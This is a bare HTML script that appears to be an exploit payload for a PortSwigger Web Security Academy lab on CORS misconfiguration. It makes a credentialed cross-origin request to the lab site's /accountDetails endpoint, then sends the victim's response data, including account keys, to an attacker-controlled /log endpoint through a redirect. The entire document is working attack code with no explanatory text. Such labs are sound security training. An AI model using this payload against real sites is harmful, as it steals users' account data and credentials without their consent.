<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','https://0a68002a03a2ddd280c4497700e90051.web-security-academy.net/accountDetails',true);
    req.withCredentials = true;
    req.send();

    function reqListener() {
        location='/log?key='+this.responseText;
    };
</script>
